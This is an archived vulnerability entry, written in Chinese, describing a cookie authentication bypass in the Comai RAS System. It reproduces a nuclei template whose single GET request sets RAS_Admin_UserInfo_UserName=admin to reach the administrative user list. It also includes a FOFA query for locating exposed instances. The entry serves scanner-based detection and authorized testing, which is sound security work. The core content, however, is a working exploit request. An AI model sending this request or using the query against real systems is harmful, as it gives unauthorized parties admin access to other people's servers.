---
title: 'comai-ras-cookie-bypass: Comai RAS System Cookie - Authentication Override'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Comai RAS System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/comai-ras-cookie-bypass.yaml
biupoc_url: https://poc.biu.life/ti/SdmnpHCU5j11n-QoAd9rxZc9eFpHwu7W-U2HMXDCLheay_ZqY0CyK526hle9XAs3d3n9rgVBLgwYfm1s2LA0iMFs4gV2-rSBZRVBo2c7bVpZarC9qe9kFS3GvFw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/comai-ras-cookie-bypass.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/121573780
---

# comai-ras-cookie-bypass: Comai RAS System Cookie - Authentication Override

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SdmnpHCU5j11n-QoAd9rxZc9eFpHwu7W-U2HMXDCLheay_ZqY0CyK526hle9XAs3d3n9rgVBLgwYfm1s2LA0iMFs4gV2-rSBZRVBo2c7bVpZarC9qe9kFS3GvFw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Comai RAS System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Comai RAS system has cookie authentication overreach, when RAS_Admin_UserInfo_UserName is set to admin, the background can be accessed

## PoC

```yaml
id: comai-ras-cookie-bypass

info:
  name: Comai RAS System Cookie - Authentication Override
  author: SleepingBag945
  severity: high
  description: |
    Comai RAS system has cookie authentication overreach, when RAS_Admin_UserInfo_UserName is set to admin, the background can be accessed
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/webapp/%E7%A7%91%E8%BF%88/%E7%A7%91%E8%BF%88%20RAS%E7%B3%BB%E7%BB%9F%20Cookie%E9%AA%8C%E8%AF%81%E8%B6%8A%E6%9D%83%E6%BC%8F%E6%B4%9E.md
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/maike-ras-cookie-bypass.yaml
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="科迈-RAS系统"
  tags: comai-ras,ras,kemai,vuln

http:
  - raw:
      - |
        GET /Server/CmxUser.php?pgid=UserList HTTP/1.1
        Host: {{Hostname}}
        cookie: RAS_Admin_UserInfo_UserName=admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "\"?pgid=User_Show"
          - "usingeKey"
          - "MachineAmount"
          - "AppLoginType"
          - "TimeType"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220133b5aac96a0af0d840afc57753d22cf61ecb1023eabef85447aa1123b5d62fd022076284766ffd5d9177fd82468f16fdcce55ff622d216fc9497f9f1d7416837847:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_comai-ras-cookie-bypass-comai-ras-system-cookie-authentication-override.yaml`](../../pocs/2025/2025_comai-ras-cookie-bypass-comai-ras-system-cookie-authentication-override.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/comai-ras-cookie-bypass.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/121573780
